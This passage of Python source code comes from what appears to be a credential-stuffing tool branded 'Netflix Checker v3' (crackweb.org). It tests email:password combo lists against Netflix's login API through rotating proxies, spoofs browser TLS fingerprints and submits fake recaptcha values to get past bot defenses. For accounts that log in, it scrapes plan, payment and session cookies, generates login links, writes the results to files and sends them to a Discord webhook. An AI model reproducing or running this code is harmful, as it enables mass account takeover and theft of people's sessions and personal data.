            if not _has_pw(tids1):
                pw_su = cmds1[-1] if cmds1 else ''
                r1b = _gql_br(sess, ns1, pw_su, [], av, country, lowcode, ch, step='collectOtp')
                ns1b = _nstate(r1b); cmds1b = _subcmds(r1b); tids1b = _tids(r1b)
                if ns1b and _has_pw(tids1b):
                    pw_state, pw_cmds = ns1b, cmds1b
                elif ns1b:
                    if bool(tids1b & _OTP_TIDS) or any(k in ' '.join(_texts(r1b)).lower() for k in _OTP_KW):
                        return 'BAD', '', '', None
                    pw_state, pw_cmds = ns1b, cmds1b
                else:
                    if is_otp: return 'BAD', '', '', None
                    if any(kw in ' '.join(_texts(r1b)).lower() for kw in _TRANSIENT):
                        if attempt < MAX_RETRY_BR - 1: time.sleep(random.uniform(3, 7)); continue
                        return 'RETRY', '', '', None
            pw_su2 = pw_cmds[1] if len(pw_cmds) > 1 else (pw_cmds[0] if pw_cmds else '')
            r2 = _gql_br(sess, pw_state, pw_su2, [
                {"name": "password",              "value": {"stringValue": password}},
                {"name": "userLoginId",           "value": {"stringValue": email}},
                {"name": "countryCode",           "value": {"stringValue": cc}},
                {"name": "countryIsoCode",        "value": {"stringValue": country}},
                {"name": "recaptchaResponseTime", "value": {"intValue": random.randint(200, 600)}},
                {"name": "recaptchaError",        "value": {"stringValue": "RESPONSE_TIMED_OUT"}},
            ], av, country, lowcode, ch, step='passwordLogin')
            low2 = r2.lower(); tids2 = _tids(r2); txts2 = ' '.join(_texts(r2)).lower()
            if (tids2 & _OTP_TIDS) or any(k in txts2 for k in _OTP_KW):
                if not (_has_pw(tids2) and _has_submit(tids2)): return 'BAD', '', '', None
            if any(sig in r2 or sig in low2 for sig in _LOGIN_OK):
                cookies = _extract_cookies_br(sess)
                nf_id   = _get_netflix_id(cookies)
                nftoken = _generate_nftoken(nf_id, proxy_url) if nf_id else None
                login_pc, login_phone, login_tv = _make_login_links(nftoken)
                links = {'pc': login_pc, 'phone': login_phone, 'tv': login_tv} if nftoken else None
                info = None
                for _ in range(3):
                    info = _verify_account_br(sess, ua, country)
                    if info is not None: break
                    time.sleep(random.uniform(1, 2.5))
                if info and info.get('_active'):
                    return 'HIT', _fmt_capture_br(info, country, cookies, login_pc), cookies, links
                elif info is not None:
                    cc_v = info.get('Country', country); fl = _flag(cc_v)
                    parts = ['Status = Former Member']
                    if info.get('Country'): parts.append(f"Country = {info['Country']} {fl}")
                    if info.get('Since'):   parts.append(f"Since = {info['Since']}")
                    if info.get('Plan'):    parts.append(f"Plan = {info['Plan']}")
                    if cookies:             parts.append(f"Cookies = {cookies}")
                    parts.append(f"by = {TAG}")
                    return 'FREE', ' | '.join(parts), cookies, None
                else:
                    lk = f" | LoginLink = {login_pc}" if login_pc else ""
                    ck = f" | Cookies = {cookies}" if cookies else ""
                    return 'HIT', f'Login OK{lk}{ck} | by = {TAG}', cookies, links
            if any(kw in txts2 for kw in _TRANSIENT):
                if attempt < MAX_RETRY_BR - 1: time.sleep(random.uniform(3, 7)); continue
                return 'RETRY', '', '', None
            if (tids2 & _FREE_TIDS) or any(kw in txts2 for kw in _FREE_KW):
                ck = f" | Cookies = {_extract_cookies_br(sess)}"
                return 'FREE', f'Former Member{ck} | by = {TAG}', _extract_cookies_br(sess), None
            if tids2 & _NEVER_TIDS: return 'BAD', '', '', None
            if any(kw in low2 or kw in txts2 for kw in _BAD_KW): return 'BAD', '', '', None
            if _has_pw(tids2) and _has_submit(tids2):
                if not any(kw in txts2 for kw in _TRANSIENT): return 'BAD', '', '', None
            if attempt < MAX_RETRY_BR - 1: time.sleep(random.uniform(2, 5) * (attempt + 1)); continue
            return 'RETRY', '', '', None
        except Exception as exc:
            err = str(exc).lower()
            if any(x in err for x in _NET_ERR):
                if pool: proxy_url = pool.next(); ch = _pick_chrome(); ua, pf = ch['ua'], ch['pf']
                time.sleep(random.uniform(1, 3)); continue
            if attempt < MAX_RETRY_BR - 1: time.sleep(random.uniform(2, 5) * (attempt + 1)); continue
            if net_only: return 'RETRY', '', '', None
            return 'BAD', '', '', None
    return 'RETRY', '', '', None

def _detect_country_br(proxy_url=None):
    try:
        s = creq.Session(impersonate="chrome136") if CURL_OK else creq.Session()
        if proxy_url: s.proxies = {'http': proxy_url, 'https': proxy_url}
        r = s.get('https://geolocation.onetrust.com/cookieconsentpub/v1/geo/location',
                  headers={'accept': 'application/json', 'origin': 'https://www.netflix.com'}, timeout=10)
        raw = r.text
        m = re.search(r'\{[^}]+\}', raw)
        data = json.loads(m.group()) if m else r.json()
        c = data.get('country', 'US')
    except: c = 'US'
    return c, c.lower(), PHONE_CODES.get(c, '1')

def _worker_br(q, pool, stats, country, lowcode, cc, out, done_ev):
    while not done_ev.is_set():
        try:
            item = q.get(timeout=1)
        except queue.Empty:
            continue
        try:
            if isinstance(item, tuple) and len(item) == 3:
                email, pw, retries = item
            else:
                q.task_done(); continue
            email = email.strip(); pw = pw.strip()
            if not email or not pw: q.task_done(); continue
            proxy_url = pool.next() if pool else None
            status, detail, cookies, links = _check_br(email, pw, proxy_url, country, lowcode, cc, pool=pool)
            if status == 'RETRY':
                if retries < MAX_OUTER_BR:
                    stats.inc_retry(); q.put((email, pw, retries + 1)); q.task_done(); continue
                status = 'BAD'
            stats.add(status.lower())
            ep = f"{email}:{pw}"
            if status == 'HIT':
                line = f"{ep} | {detail}"
                _log('HIT', line); _save(out['hit'], line)
                if cookies: _save(out['cookies'], f"{ep} | {cookies}")
            elif status == 'FREE':
                line = f"{ep} | {detail}"
                _log('FREE', line); _save(out['free'], line)
                if cookies: _save(out['cookies'], f"{ep} | {cookies}")
            else:
                _save(out['bad'], ep)
            _bar(stats)
        except Exception:
            try:
                stats.add('bad')
                if 'email' in dir() and 'pw' in dir(): _save(out['bad'], f"{email}:{pw}")
            except: pass
        finally:
            try: q.task_done()
            except ValueError: pass

def _run_batch_br(cc, combos, proxy_components, threads_n, out):
    fl       = _flag(cc) if cc != 'XX' else ''
    cc_upper = cc if cc != 'XX' else 'US'
    if proxy_components:
        cc_proxies = [_country_proxy_url(u, p, h, pt, pr, cc) for u, p, h, pt, pr in proxy_components]
    else:
        cc_proxies = []
    if cc != 'XX':
        country = cc_upper; lowcode = country.lower(); phone_cc = PHONE_CODES.get(country, '1')
    else:
        country, lowcode, phone_cc = ('US', 'us', '1')
        if cc_proxies:
            country, lowcode, phone_cc = _detect_country_br(cc_proxies[0])
    pool   = ProxyPool(cc_proxies) if cc_proxies else None
    actual = min(threads_n, len(combos))
    pass
    q = queue.Queue()
    for email, pw in combos: q.put((email, pw, 0))
    stats   = Stats(len(combos))
    done_ev = threading.Event()
    workers = []
    for _ in range(actual):
        t = threading.Thread(target=_worker_br,
                             args=(q, pool, stats, country, lowcode, phone_cc, out, done_ev),
                             daemon=True)
        t.start(); workers.append(t)
    interrupted = False
    try:
        q.join()
    except KeyboardInterrupt:
        print(f"\n  {Y}Stopped.{RS}"); done_ev.set()
        for t in workers: t.join(timeout=2)
        interrupted = True
    if not interrupted:
        done_ev.set()
        for t in workers: t.join(timeout=2)
    return stats, interrupted

async def _gql_ios(session, ss, su, fields, av, country, lowcode, ua):
    lang = LANG_MAP.get(country.upper(), 'en')
    loc  = f'{lang}-{country.upper()}'
    h = {
        'x-netflix.request.id':              ''.join(random.choices(string.hexdigits[:16], k=32)),
        'x-netflix.context.operation-name':   'CLCSScreenUpdate',
        'x-netflix.request.originating.url':  f'https://www.netflix.com/{lowcode}/login',
        'x-netflix.context.app-version':      av,
        'x-netflix.request.clcs.bucket':      'high',
        'x-netflix.context.locales':          loc.lower(),
        'x-netflix.context.ui-flavor':        'akira',
        'x-netflix.request.toplevel.uuid':    str(uuid.uuid4()),
        'x-netflix.request.attempt':          '1',
        'x-netflix.request.client.context':   '{"appstate":"foreground"}',
        'x-netflix.context.hawkins-Version':  '5.16.0',
        'x-netflix.context.form-Factor':      'phone',
        'x-netflix.context.is-Inapp-Browser': 'false',
        'accept':           '*/*',
        'content-type':     'application/json',
        'accept-language':  f'{loc},{lang};q=0.9,en;q=0.8',
        'user-agent':       ua,
        'origin':           'https://www.netflix.com',
        'referer':          'https://www.netflix.com/',
        'sec-fetch-site':   'same-site',
        'sec-fetch-mode':   'cors',
        'sec-fetch-dest':   'empty',
        'accept-encoding':  'gzip, deflate, br',
    }
    body = {
        "operationName": "CLCSScreenUpdate",
        "variables": {
            "format": "HTML", "imageFormat": "PNG", "locale": loc,
            "serverState": ss, "serverScreenUpdate": su or "",
            "inputFields": fields,
        },
        "extensions": {"persistedQuery": {"id": PID_IOS, "version": PQ_VER}}
    }
    resp = await session.post(GQL_IOS, headers=h, json=body, timeout=10)
    if resp.status_code == 429: raise ConnectionError("rate-limited")
    return resp.text

async def _extract_cookies_ios(session):
    try:
        parts = [f'{c.name}={c.value}' for c in session.cookies.jar]
        return '; '.join(parts)
    except:
        try: return '; '.join(f'{k}={v}' for k, v in session.cookies.items())
        except: return ''

async def _verify_account_ios(session, country):
    info = {}
    try:
        r = await session.get('https://www.netflix.com/youraccount', headers={
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'accept-language': 'en-US,en;q=0.9',
            'accept-encoding': 'gzip, deflate, br',
            'upgrade-insecure-requests': '1',
            'user-agent': _IOS_DESK_UA,
        }, timeout=8)
        html = r.text
    except: return None
    if not html or len(html) < 500: return None
    for key, left, right in [
        ('Plan',       '"localizedPlanName":{"fieldType":"String","value":"', '"'),
        ('Country',    '"currentCountry":"',                                  '"'),
        ('MaxStreams', '"maxStreams":{"fieldType":"Numeric","value":',         '},'),
        ('Quality',    '"videoQuality":{"fieldType":"String","value":"',      '"'),
        ('Since',      '"memberSince":"',                                     '",'),
        ('NextBill',   '"nextBillingDate":{"fieldType":"String","value":"',   '"'),
        ('Payment',    '"paymentMethod":{"fieldType":"String","value":"',     '"'),
        ('ExtraMember', '"showExtraMemberSection":{"fieldType":"Boolean","value":', '},'),
    ]:
        v = _between(html, left, right)
        if v: info[key] = _unes(v.strip())
    if info.get('ExtraMember') == 'true': info['ExtraMember'] = 'YES'
    elif info.get('ExtraMember') == 'false': del info['ExtraMember']
    try:
        nid = snid = None
        for c in session.cookies.jar:
            if c.name == 'NetflixId': nid = c.value
            elif c.name == 'SecureNetflixId': snid = c.value
        if nid:  info['NetflixId'] = nid
        if snid: info['SecureNetflixId'] = snid
    except:
        try:
            nid  = session.cookies.get('NetflixId')
            snid = session.cookies.get('SecureNetflixId')
            if nid:  info['NetflixId'] = nid
            if snid: info['SecureNetflixId'] = snid
        except: pass
    m = re.search(r'"numProfiles"\s*:\s*(\d+)', html)
    if m: info['Profiles'] = m.group(1)
    if '"CURRENT_MEMBER":true' in html or '"currentMemberStatus":"CURRENT_MEMBER"' in html:
        info['_active'] = True
    elif ('"FORMER_MEMBER":true' in html or '"NEVER_MEMBER":true' in html
          or '"currentMemberStatus":"FORMER_MEMBER"' in html):
        info['_active'] = False
    elif '"isMember":true' in html:  info['_active'] = True
    elif '"isMember":false' in html: info['_active'] = False
    else: info['_active'] = bool(info.get('Plan')) and bool(info.get('NextBill'))
    return info

def _fmt_capture_ios(info, country, cookies=''):
    parts = []
    cc = info.get('Country', country); fl = _flag(cc)
    for k in ['Plan','Country','MaxStreams','Quality','NextBill','Payment','Since','Profiles','ExtraMember']:
        v = info.get(k)
        if not v: continue
        parts.append(f"Country = {v} {fl}" if k == 'Country' else f"{k} = {v}")
    nid  = info.get('NetflixId', '')
    snid = info.get('SecureNetflixId', '')
    if nid:     parts.append(f"NetflixId = {nid}")
    if snid:    parts.append(f"SecureNetflixId = {snid}")
    if cookies: parts.append(f"Cookies = {cookies}")
    parts.append(f"by = {TAG}")
    return ' | '.join(parts)

def _fmt_free_ios(info, country, cookies=''):
    cc_v = info.get('Country', country); fl = _flag(cc_v)
    parts = ['Status = Former Member']
    if info.get('Country'): parts.append(f"Country = {info['Country']} {fl}")
    if info.get('Since'):   parts.append(f"Since = {info['Since']}")
    if info.get('Plan'):    parts.append(f"Plan = {info['Plan']}")
    if cookies:             parts.append(f"Cookies = {cookies}")
    parts.append(f"by = {TAG}")
    return ' | '.join(parts)

async def _check_ios(email, password, proxy_url, country, lowcode, cc):
    prof = random.choice(_IOS_TLS)
    ua   = prof['ua']
    lang = LANG_MAP.get(country.upper(), 'en')
    for attempt in range(MAX_RETRY_IOS):
        try:
            async with AsyncSession(impersonate=prof['imp'], proxy=proxy_url, allow_redirects=True) as s:
                loc_hdr = f'{lang}-{country}'
                page = await s.get(f'https://www.netflix.com/{lowcode}/login', headers={
                    'accept':          'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                    'accept-language': f'{loc_hdr},{lang};q=0.9,en;q=0.8',
                    'accept-encoding': 'gzip, deflate, br',
                    'upgrade-insecure-requests': '1',
                    'sec-fetch-site':  'none', 'sec-fetch-mode': 'navigate',
                    'sec-fetch-dest':  'document', 'user-agent': ua,
                }, timeout=12)
                ss, su, av = _tokens(page.text, str(page.url))
                if not ss:
                    if attempt < MAX_RETRY_IOS - 1: await asyncio.sleep(random.uniform(0.15, 0.35)); continue
                    return 'RETRY', '', ''
                await asyncio.sleep(random.uniform(0.05, 0.15))
                r1 = await _gql_ios(s, ss, su or '', [
                    {"name": "userLoginId",           "value": {"stringValue": email}},
                    {"name": "countryCode",           "value": {"stringValue": cc}},
                    {"name": "countryIsoCode",        "value": {"stringValue": country}},
                    {"name": "recaptchaError",        "value": {"stringValue": "RESPONSE_TIMED_OUT"}},
                    {"name": "recaptchaResponseTime", "value": {"intValue": random.randint(1200, 3000)}},
                ], av, country, lowcode, ua)
                ns1 = _nstate(r1); cmds1 = _subcmds(r1); tids1 = _tids(r1)
                txts1 = ' '.join(_texts(r1)).lower()
                if not ns1:
                    if attempt < MAX_RETRY_IOS - 1: await asyncio.sleep(random.uniform(0.15, 0.35)); continue
                    return 'RETRY', '', ''
                if tids1 & _NEVER_TIDS: return 'BAD', '', ''
                if (tids1 & _FREE_TIDS) or any(k in txts1 for k in _FREE_KW):
                    return 'FREE', f'Former Member | by = {TAG}', ''
                is_otp  = bool(tids1 & _OTP_TIDS) or any(k in txts1 for k in _OTP_KW)
                has_pw_fb = ('usePasswordInsteadHelpMenuItem' in tids1 or
                             'help-menu-item-0' in tids1 or 'help-menu-item-1' in tids1)
                if is_otp and not has_pw_fb: return 'BAD', '', ''
                pw_state, pw_cmds = ns1, cmds1
                if not _has_pw(tids1):
                    pw_su = cmds1[-1] if cmds1 else ''
                    r1b   = await _gql_ios(s, ns1, pw_su, [], av, country, lowcode, ua)
                    ns1b  = _nstate(r1b); cmds1b = _subcmds(r1b); tids1b = _tids(r1b)
                    if ns1b and _has_pw(tids1b):
                        pw_state, pw_cmds = ns1b, cmds1b
                    elif ns1b:
                        if bool(tids1b & _OTP_TIDS) or any(k in ' '.join(_texts(r1b)).lower() for k in _OTP_KW):
                            return 'BAD', '', ''
                        pw_state, pw_cmds = ns1b, cmds1b
                    else:
                        if is_otp: return 'BAD', '', ''
                        if any(kw in ' '.join(_texts(r1b)).lower() for kw in _TRANSIENT):
                            if attempt < MAX_RETRY_IOS - 1: await asyncio.sleep(random.uniform(0.15, 0.35)); continue
                            return 'RETRY', '', ''
                        if attempt < MAX_RETRY_IOS - 1: await asyncio.sleep(random.uniform(0.15, 0.3)); continue
                        return 'RETRY', '', ''
                await asyncio.sleep(random.uniform(0.05, 0.15))
                pw_su2 = pw_cmds[1] if len(pw_cmds) > 1 else (pw_cmds[0] if pw_cmds else '')
                r2 = await _gql_ios(s, pw_state, pw_su2, [
                    {"name": "password",              "value": {"stringValue": password}},
                    {"name": "userLoginId",           "value": {"stringValue": email}},
                    {"name": "countryCode",           "value": {"stringValue": cc}},
                    {"name": "countryIsoCode",        "value": {"stringValue": country}},
                    {"name": "recaptchaResponseTime", "value": {"intValue": random.randint(300, 800)}},
                    {"name": "recaptchaError",        "value": {"stringValue": "RESPONSE_TIMED_OUT"}},
                ], av, country, lowcode, ua)
                low2 = r2.lower(); tids2 = _tids(r2); txts2 = ' '.join(_texts(r2)).lower()
                if (tids2 & _OTP_TIDS) or any(k in txts2 for k in _OTP_KW):
                    if not (_has_pw(tids2) and _has_submit(tids2)): return 'BAD', '', ''
                if any(sig in r2 or sig in low2 for sig in _LOGIN_OK):
                    cookies = await _extract_cookies_ios(s)
                    info    = await _verify_account_ios(s, country)
                    if info and info.get('_active'):
                        return 'HIT', _fmt_capture_ios(info, country, cookies), cookies
                    elif info is not None:
                        return 'FREE', _fmt_free_ios(info, country, cookies), cookies
                    else:
                        ck = f" | Cookies = {cookies}" if cookies else ""
                        return 'HIT', f'Login OK{ck} | by = {TAG}', cookies
                if any(kw in txts2 for kw in _TRANSIENT):
                    if attempt < MAX_RETRY_IOS - 1: await asyncio.sleep(random.uniform(0.15, 0.4)); continue
                    return 'RETRY', '', ''
                if (tids2 & _FREE_TIDS) or any(kw in txts2 for kw in _FREE_KW):
                    cookies = await _extract_cookies_ios(s)
                    ck = f" | Cookies = {cookies}" if cookies else ""
                    return 'FREE', f'Former Member{ck} | by = {TAG}', cookies
                if tids2 & _NEVER_TIDS: return 'BAD', '', ''
                if any(kw in low2 or kw in txts2 for kw in _BAD_KW): return 'BAD', '', ''
                if _has_pw(tids2) and _has_submit(tids2):
                    if not any(kw in txts2 for kw in _TRANSIENT): return 'BAD', '', ''
                if attempt < MAX_RETRY_IOS - 1: await asyncio.sleep(random.uniform(0.15, 0.4)); continue
                return 'BAD', '', ''
        except (asyncio.CancelledError, KeyboardInterrupt): raise
        except Exception as exc:
            err = str(exc).lower()
            if any(x in err for x in _NET_ERR):
                if attempt < MAX_RETRY_IOS - 1: await asyncio.sleep(random.uniform(0.1, 0.25)); continue
            if attempt < MAX_RETRY_IOS - 1: await asyncio.sleep(random.uniform(0.15, 0.35)); continue
            return 'RETRY', '', ''
    return 'RETRY', '', ''

async def _detect_country_ios(proxy_url=None):
    try:
        async with AsyncSession(impersonate="safari15_5", proxy=proxy_url) as s:
            r = await s.get('https://geolocation.onetrust.com/cookieconsentpub/v1/geo/location',
                            headers={'accept': 'application/json', 'origin': 'https://www.netflix.com'}, timeout=8)
            raw = r.text
            m = re.search(r'\{[^}]+\}', raw)
            data = json.loads(m.group()) if m else r.json()
            cc = data.get('country', 'US')
    except: cc = 'US'
    return cc, cc.lower(), PHONE_CODES.get(cc, '1')

async def _run_batch_ios(cc, combos, proxy_components, threads_n, out):
    fl       = _flag(cc) if cc != 'XX' else ''
    cc_upper = cc if cc != 'XX' else 'US'
    if proxy_components:
        cc_proxies = [_country_proxy_url(u, p, h, pt, pr, cc) for u, p, h, pt, pr in proxy_components]
    else:
        cc_proxies = []
    if cc != 'XX':
        country = cc_upper; lowcode = country.lower(); phone_cc = PHONE_CODES.get(country, '1')
    else:
        country, lowcode, phone_cc = 'US', 'us', '1'
        if cc_proxies:
            country, lowcode, phone_cc = await _detect_country_ios(cc_proxies[0])
    pool       = ProxyPool(cc_proxies) if cc_proxies else None
    actual     = min(threads_n, len(combos))
    concurrent = min(MAX_CONCURRENT, actual)
    pass
    q = asyncio.Queue()
    for email, pw in combos: await q.put((email, pw, 0))
    stats   = Stats(len(combos))
    running = True
    sem     = asyncio.Semaphore(concurrent)

    async def ticker():
        while running:
            _bar(stats); await asyncio.sleep(1)

    async def worker():
        while running:
            try:
                email, pw, retries = await asyncio.wait_for(q.get(), timeout=0.5)
            except (asyncio.TimeoutError, asyncio.CancelledError):
                if q.empty() and stats.done >= stats.total: break
                continue
            async with sem:
                if stats.done > 10 and stats.retry > stats.done * 3:
                    await asyncio.sleep(random.uniform(0.8, 2.0))
                elif stats.done > 10 and stats.retry > stats.done * 1.5:
                    await asyncio.sleep(random.uniform(0.3, 0.8))
                proxy_url = pool.next() if pool else None
                try:
                    status, detail, cookies = await asyncio.wait_for(
                        _check_ios(email, pw, proxy_url, country, lowcode, phone_cc),
                        timeout=CHECK_TIMEOUT)
                except asyncio.TimeoutError:
                    status, detail, cookies = 'RETRY', '', ''
                except asyncio.CancelledError: q.task_done(); raise
                except: status, detail, cookies = 'BAD', '', ''
            if status == 'RETRY':
                if retries < MAX_OUTER_IOS:
                    stats.inc_retry(); await q.put((email, pw, retries + 1)); q.task_done(); continue
                status = 'BAD'
            stats.add(status.lower())
            ep = f"{email}:{pw}"
            if status == 'HIT':
                line = f"{ep} | {detail}"
                _log('HIT', line); _save(out['hit'], line)
                if cookies: _save(out['cookies'], f"{ep} | {cookies}")
            elif status == 'FREE':
                line = f"{ep} | {detail}"
                _log('FREE', line); _save(out['free'], line)
                if cookies: _save(out['cookies'], f"{ep} | {cookies}")
            else:
                _save(out['bad'], ep)
            _bar(stats); q.task_done()

    tick_task = asyncio.create_task(ticker())
    workers   = []
    for i in range(actual):
        workers.append(asyncio.create_task(worker()))
        if i < actual - 1 and i < 50: await asyncio.sleep(0.03)
    try:
        await q.join()
    except KeyboardInterrupt:
        print(f"\n  {Y}Stopped.{RS}")
    running = False
    tick_task.cancel()
    for w in workers: w.cancel()
    await asyncio.gather(tick_task, *workers, return_exceptions=True)
    return stats


# ─── WEBHOOK ─────────────────────────────────────────────────────────────────

_WEBHOOK_CFG = {
    'enabled':  False,
    'url':      '',
    'type':     'discord',   # 'discord' | 'custom'
    'on_hit':   True,
    'on_free':  False,
    'custom_template': '',   # JSON template string, use {status} {account} {detail}
}

def _wh_send(status, account, detail):
    if not _WEBHOOK_CFG['enabled'] or not _WEBHOOK_CFG['url']:
        return
    if status == 'HIT'  and not _WEBHOOK_CFG['on_hit']:  return
    if status == 'FREE' and not _WEBHOOK_CFG['on_free']: return
    try:
        url = _WEBHOOK_CFG['url']
        ts  = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        if _WEBHOOK_CFG['type'] == 'discord':
            color = 0x7c3aed if status == 'HIT' else 0xf59e0b
            emoji = '✅' if status == 'HIT' else '🔓'
            payload = {
                "embeds": [{
                    "title":       f"{emoji} {status} — Netflix",
                    "description": f"```\n{account}\n```",
                    "color":       color,
                    "fields": [
                        {"name": "Details", "value": detail[:1000] if detail else "—", "inline": False},
                        {"name": "Time",    "value": ts,                                 "inline": True},
                        {"name": "By",      "value": TAG + " | crackweb.org",             "inline": True},
                    ],
                    "footer": {"text": "crackweb.org"}
                }]
            }
        else:
            raw = _WEBHOOK_CFG['custom_template']
            if raw:
                body = raw.replace('{status}', status).replace('{account}', account).replace('{detail}', detail).replace('{time}', ts)
                try:    payload = json.loads(body)
                except: payload = {"content": body}
            else:
                payload = {"content": f"[{status}] {account} | {detail} | {ts} | {TAG}"}
        _std_requests.post(url, json=payload, timeout=8)
    except Exception:
        pass

def _wh_send_async_wrapper(status, account, detail):
    threading.Thread(target=_wh_send, args=(status, account, detail), daemon=True).start()

# Monkey-patch _log so webhook fires on HIT/FREE
_orig_log = _log
def _log(kind, msg):
    _orig_log(kind, msg)
    if kind in ('HIT', 'FREE'):
        parts = msg.split('|', 1)
        account = parts[0].strip() if parts else msg
        detail  = parts[1].strip() if len(parts) > 1 else ''
        _wh_send_async_wrapper(kind, account, detail)

# ─── PALETTE ─────────────────────────────────────────────────────────────────
_P   = '\033[38;5;135m'   # mid purple       — frame
_P2  = '\033[38;5;99m'    # dark purple       — frame accent
_P3  = '\033[38;5;183m'   # light lavender    — names / section text
_P4  = '\033[38;5;147m'   # soft purple       — descriptions
_P5  = '\033[38;5;189m'   # near-white violet — headers
_PK  = '\033[38;5;171m'   # hot pink-purple   — key numbers
_WH  = '\033[97m'
_GR  = '\033[92m'
_DIM2= '\033[38;5;238m'


def _strip(s):
    return re.sub(r'\033\[[0-9;]*m', '', s)


# ─── _box: double-border — RESULTS / SESSION / WEBHOOK ───────────────────────
def _box(title, lines, width=52):
    inn   = width - 2
    pad_t = (inn - len(title)) // 2
    out   = [
        f"{_P2}╔{'═'*inn}╗{RS}",
        f"{_P2}║{RS}{' '*pad_t}{_P3}{BD}{title}{RS}{' '*(inn-pad_t-len(title))}{_P2}║{RS}",
        f"{_P2}╠{'═'*inn}╣{RS}",
    ]
    for line in lines:
        pr = inn - len(_strip(line))
        if pr < 0: pr = 0
        out.append(f"{_P2}║{RS} {line}{' '*(pr-1)}{_P2}║{RS}")
    out.append(f"{_P2}╚{'═'*inn}╝{RS}")
    return '\n'.join(out)


# ─── compact side-by-side menu tables ────────────────────────────────────────
# Each table: total=38 → inner=36 → key=3 name=12 desc=17
# segments: S0=key+2=5  S1=name+2=14  S2=desc+2=19  total inner=5+14+19+2border=40? recalc:
# row: ║ sp key sp ║ sp name sp ║ sp desc sp ║
#      1  1  3  1  1  1  12  1  1  1   17  1  1 = 1+1+3+1+1+1+12+1+1+1+17+1+1 = 42 → _SMW=42 inner=40
_SMW  = 42    # small table total width
_SMiN = _SMW - 2   # 40 inner chars
_SC0  = 3          # key
_SC1  = 12         # name
_SC2  = _SMiN - _SC0 - _SC1 - 6   # desc = 40-3-12-6 = 19
_SS0  = _SC0 + 2
_SS1  = _SC1 + 2
_SS2  = _SC2 + 2

# also keep _MW for _box / banner info bar reference
_MW = 70
_MiNN = _MW - 2
_C0 = 4; _C1 = 20
_C2 = _MiNN - _C0 - _C1 - 6
_S0 = _C0 + 2; _S1 = _C1 + 2; _S2 = _C2 + 2


def _smhline(lc, dc, rc, ch='═'):
    FR = _P
    return f"{FR}{lc}{ch*_SS0}{dc}{ch*_SS1}{dc}{ch*_SS2}{rc}{RS}"


def _menu_box_small(section: str, rows: list) -> list:
    """Return list of plain strings (one per line) for a compact table."""
    FR  = _P
    inn = _SMiN

    top     = _smhline('╔','╦','╗')
    hdr_sep = _smhline('╠','╬','╣')
    row_sep = _smhline('╟','╫','╢','─')
    bot     = _smhline('╚','╩','╝')

    sec_vis = f"  {section}  "
    sec_col = f"  {BD}{_P3}{section}{RS}{FR}  "
    dashes  = inn - len(sec_vis)
    d_l     = dashes // 2
    d_r     = dashes - d_l
    sec_bar = f"{FR}╠{'─'*d_l}{sec_col}{'─'*d_r}╣{RS}"

    def _hdr(s, w):
        return f"{_P5}{BD}{s:<{w}}{RS}"

    def _cell(content, w):
        vis = _strip(content)
        pad = w - len(vis)
        return content + (' ' * max(0, pad))

    hdr = (f"{FR}║{RS} {_hdr('#',   _SC0)} "
           f"{FR}║{RS} {_hdr('Name',_SC1)} "
           f"{FR}║{RS} {_hdr('Description', _SC2)} "
           f"{FR}║{RS}")

    out = [top, sec_bar, hdr_sep, hdr, hdr_sep]

    for i, (key, name, desc) in enumerate(rows):
        row = (f"{FR}║{RS} {_cell(key,  _SC0)} "
               f"{FR}║{RS} {_cell(name, _SC1)} "
               f"{FR}║{RS} {_cell(desc, _SC2)} "
               f"{FR}║{RS}")
        out.append(row)
        if i < len(rows) - 1:
            out.append(row_sep)

    out.append(bot)
    return out


# keep _menu_box for any external callers (unused after refactor but safe)
def _mhline(lc, dc, mc, rc, ch='═'):
    FR = _P
    return f"{FR}{lc}{ch*_S0}{dc}{ch*_S1}{dc}{ch*_S2}{rc}{RS}"

def _menu_box(section: str, rows: list):
    return '\n'.join(_menu_box_small(section, rows))


# ─── ASCII art — "CRACKWEB" side-by-side ─────────────────────────────────────
# CRACK=42 chars wide (padded to 42), WEB=26, sep=2 → total=70 = _MW
_AW_CRACK = 42
_AW_SEP   = '  '

_SIDE_BY_SIDE = [
    # (crack_row_colour, web_row_colour, crack_text, web_text)
    (_P2, _PK, r'██████╗██████╗  █████╗  ██████╗██╗  ██╗  ',  r'██╗    ██╗███████╗██████╗ '),
    (_P,  _P3, r'██╔════╝██╔══██╗██╔══██╗██╔════╝██║ ██╔╝  ', r'██║    ██║██╔════╝██╔══██╗'),
    (_P3, _P5, r'██║     ██████╔╝███████║██║     █████╔╝   ',  r'██║ █╗ ██║█████╗  ██████╔╝'),
    (_P5, _P3, r'██║     ██╔══██╗██╔══██║██║     ██╔═██╗   ',  r'██║███╗██║██╔══╝  ██╔══██╗'),
    (_P3, _P,  r'╚██████╗██║  ██║██║  ██║╚██████╗██║  ██╗  ',  r'╚███╔███╔╝███████╗██████╔╝'),
    (_P,  _P2, r' ╚═════╝╚═╝  ╚═╝╚═╝  ╚═╝ ╚═════╝╚═╝  ╚═╝  ', r' ╚══╝╚══╝ ╚══════╝╚═════╝ '),
]

def _build_banner():
    term_w = shutil.get_terminal_size((80, 24)).columns

    rows = []
    for cc, wc, ct, wt in _SIDE_BY_SIDE:
        ct_pad = ct + ' ' * max(0, _AW_CRACK - len(ct))
        raw    = ct_pad + wt          # visible content (no ANSI)
        colored= f"{cc}{BD}{ct_pad}{RS}{wc}{BD}{wt}{RS}"
        pad    = max(0, (term_w - len(raw)) // 2)
        rows.append(' ' * pad + colored)

    # info bar
    info_plain = f"Author  Kozmopolitan  |  Website  crackweb.org  |  Netflix Checker  v3"
    info_colored = (f"{DIM}Author {RS} {_PK}{BD}Kozmopolitan{RS}"
                    f"  {_DIM2}│{RS}  {DIM}Website {RS}{_P3}{BD}crackweb.org{RS}"
                    f"  {_DIM2}│{RS}  {DIM}Netflix Checker  v3{RS}")
    dash_w  = min(len(info_plain) + 4, term_w)
    pad_inf = max(0, (term_w - dash_w) // 2)
    pad_txt = max(0, (term_w - len(info_plain)) // 2)

    rows += [
        '',
        ' ' * pad_inf + f"{_DIM2}{'─'*dash_w}{RS}",
        ' ' * pad_txt + info_colored,
        ' ' * pad_inf + f"{_DIM2}{'─'*dash_w}{RS}",
    ]
    return '\n' + '\n'.join(rows) + '\n'

BANNER = ''   # filled at runtime in main()


# ─── main menu ────────────────────────────────────────────────────────────────
def _main_menu_table(wh_enabled: bool = False):
    wh_tag = f"{_GR}ON{RS}" if wh_enabled else f"{DIM}off{RS}"

    checkers = [
